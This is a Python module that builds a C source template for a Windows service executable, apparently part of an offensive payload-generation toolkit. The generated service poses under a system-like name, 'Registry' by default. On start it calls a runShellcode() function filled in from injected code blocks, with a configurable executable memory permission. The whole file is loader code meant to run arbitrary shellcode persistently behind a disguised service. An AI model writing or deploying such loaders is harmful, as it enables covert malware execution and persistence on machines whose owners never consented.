from string import Template

class service:
    def __init__(self, arguments):
        self.memoryPermission = 'PAGE_EXECUTE_READ'
        self.servicename = 'Registry'
        if 'perm' in arguments:
            if arguments['perm'] == 'rwx':
                self.memoryPermission = 'PAGE_EXECUTE_READWRITE'
        if 'servicename' in arguments:
            self.servicename = arguments['servicename']

    def imports(self) -> list[str]:
        return ["#include <windows.h>", 
                "#include <stdio.h>"]

    def compilerOptions(self) -> list[str]:
        return ['-municode', 
                '-mwindows']

    def template(self) -> str:
        return Template("""
{imports}

SERVICE_STATUS ServiceStatus;
SERVICE_STATUS_HANDLE ServiceStatusHandle;

void ServiceControlHandler(DWORD control) {{
	switch (control) {{
		case SERVICE_CONTROL_PAUSE:
			ServiceStatus.dwCurrentState = SERVICE_PAUSED;
			break;
		case SERVICE_CONTROL_CONTINUE:
			ServiceStatus.dwCurrentState = SERVICE_RUNNING;
			break;
		case SERVICE_CONTROL_STOP:
		case SERVICE_CONTROL_SHUTDOWN:
			ServiceStatus.dwCurrentState = SERVICE_STOPPED;
			break;
	}}
	SetServiceStatus(ServiceStatusHandle, &ServiceStatus);
}}

{codeblocks}

int runShellcode(){{

	{template}

}}

void ServiceMain(DWORD argc, LPWSTR *argv) {{
	// Setup service
	ServiceStatus.dwServiceType = SERVICE_WIN32_OWN_PROCESS;
	ServiceStatus.dwCurrentState = SERVICE_RUNNING;
	ServiceStatus.dwControlsAccepted = SERVICE_ACCEPT_PAUSE_CONTINUE | SERVICE_ACCEPT_STOP | SERVICE_ACCEPT_SHUTDOWN;
	ServiceStatus.dwWin32ExitCode = NO_ERROR ;
	ServiceStatus.dwServiceSpecificExitCode = 0;
	ServiceStatus.dwCheckPoint = 0;
	ServiceStatus.dwWaitHint = 0;

	ServiceStatusHandle = RegisterServiceCtrlHandler(L"TempLoggerService", ServiceControlHandler);
	if (ServiceStatusHandle == 0)
		return;

	if (SetServiceStatus(ServiceStatusHandle, &ServiceStatus) == 0)
		return;
	
    runShellcode();

	// Service main loop
	while (ServiceStatus.dwCurrentState != SERVICE_STOPPED) {{
		if (ServiceStatus.dwCurrentState == SERVICE_RUNNING)
            Sleep(5000);
	}}
}}

int wWinMain(HINSTANCE instance, HINSTANCE previnstance, LPWSTR cmdline, int showcmd) {{
	SERVICE_TABLE_ENTRY StartTable[] = {{ {{L"$serviceName", ServiceMain}}, {{NULL, NULL}} }};
	StartServiceCtrlDispatcher(StartTable);
	return 0;
}}
""").substitute(serviceName=self.servicename, memoryPermission=self.memoryPermission)